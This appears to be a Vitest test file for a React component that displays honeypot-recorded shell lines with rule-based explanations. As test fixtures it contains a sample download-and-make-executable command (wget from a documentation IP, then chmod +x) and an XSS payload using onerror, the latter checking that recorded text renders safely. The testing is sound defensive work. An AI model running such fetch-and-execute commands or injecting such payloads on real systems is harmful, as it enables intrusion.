// @vitest-environment jsdom
import { cleanup, render } from '@testing-library/react'
import { afterEach, beforeEach, expect, it, vi } from 'vitest'
import { ReadingDetail, ReadingLine, RecordedLine } from './LineReading'
import type { LineReading } from '#/data/types'

const chosen = vi.hoisted(() => ({ palette: 'verbatim' }))
vi.mock('#/lib/prefs', () => ({ usePreferences: () => chosen }))

beforeEach(() => {
  chosen.palette = 'verbatim'
})
afterEach(cleanup)

// Documentation addresses and an invented command: no captured data.
const line = 'cd /tmp; wget http://192.0.2.7/x; chmod +x x'
const reading: LineReading = {
  clauses: [
    {
      text: 'Fetches a file from 192.0.2.7.',
      rule: 'cowrie.command.fetch',
      fields: ['honeypot.input'],
      start: 9,
      end: 32,
    },
    {
      text: 'Makes a file executable.',
      rule: 'cowrie.command.chmod',
      fields: ['honeypot.input'],
      start: 34,
      end: 44,
    },
  ],
}

it('keeps every recorded character and marks only what the reading quotes', () => {
  const { container } = render(<RecordedLine text={line} reading={reading} />)
  expect(container.textContent).toBe(line)
  expect(
    [...container.querySelectorAll('mark')].map((m) => m.textContent),
  ).toEqual(['wget http://192.0.2.7/x', 'chmod +x x'])
})

it('sets recorded text as text, never as markup or a link', () => {
  const hostile =
    '<img src=x onerror=alert(1)> http://192.0.2.7/ <a href="/x">x</a>'
  const { container } = render(
    <RecordedLine
      text={hostile}
      reading={{
        clauses: [
          { text: 'A request.', rule: 'r', fields: ['f'], start: 0, end: 28 },
        ],
      }}
    />,
  )
  expect(container.textContent).toBe(hostile)
  expect(container.querySelector('img, a, script')).toBeNull()
})

it('leaves a span unmarked when it does not fit the text', () => {
  const off: LineReading = {
    clauses: [
      { text: 'One.', rule: 'r', fields: ['f'], start: 3, end: 400 },
      { text: 'Two.', rule: 'r', fields: ['f'], start: 5, end: 2 },
      { text: 'Three.', rule: 'r', fields: ['f'] },
    ],
  }
  const { container } = render(<RecordedLine text={line} reading={off} />)
  expect(container.textContent).toBe(line)
  expect(container.querySelector('mark')).toBeNull()
})

it('shows the sentences of the backend, unchanged, under the line', () => {
  const { container } = render(<ReadingLine reading={reading} />)
  expect(container.textContent).toBe(
    'Fetches a file from 192.0.2.7. Makes a file executable.',
  )
})

it('names the rule and the fields of every sentence on the event page', () => {
  const { container } = render(<ReadingDetail reading={reading} />)
  expect(container.textContent).toContain('cowrie.command.fetch')
  expect(container.textContent).toContain('cowrie.command.chmod')
  expect(container.textContent).toContain('honeypot.input')
})

it('has no reading where no rule matched, and says so on the event page', () => {
  expect(
    render(<ReadingLine reading={undefined} />).container.textContent,
  ).toBe('')
  expect(
    render(<ReadingDetail reading={undefined} />).container.textContent,
  ).toContain('no rule covers this line')
})

it('changes nothing for a reader who has not chosen the new look', () => {
  chosen.palette = 'claude'
  const recorded = render(<RecordedLine text={line} reading={reading} />)
  expect(recorded.container.textContent).toBe(line)
  expect(recorded.container.querySelector('mark')).toBeNull()
  expect(render(<ReadingLine reading={reading} />).container.textContent).toBe(
    '',
  )
  expect(
    render(<ReadingDetail reading={reading} />).container.textContent,
  ).toBe('')
  expect(
    render(<ReadingDetail reading={undefined} />).container.textContent,
  ).toBe('')
})
